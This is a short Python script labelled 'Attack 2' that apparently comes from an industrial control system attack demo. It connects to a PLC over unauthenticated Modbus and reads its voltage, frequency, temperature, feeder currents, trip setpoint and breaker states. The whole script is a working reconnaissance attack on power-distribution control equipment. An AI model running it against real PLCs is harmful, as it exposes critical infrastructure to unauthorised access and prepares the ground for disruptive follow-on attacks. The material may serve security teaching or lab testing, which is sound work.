"""Attack 2: read every value from the PLC. Modbus has no login, so this just works."""
from common import connect

c = connect()
hr = c.read_holding_registers(0, count=11, slave=1).registers
co = c.read_coils(0, count=3, slave=1).bits[:3]
print(f"voltage={hr[0]} V  frequency={hr[1]/100} Hz  temperature={hr[2]} C")
print(f"feeder currents={hr[3:6]} A  trip setpoint={hr[10]} C")
print("breakers:", ["CLOSED" if b else "OPEN" for b in co])
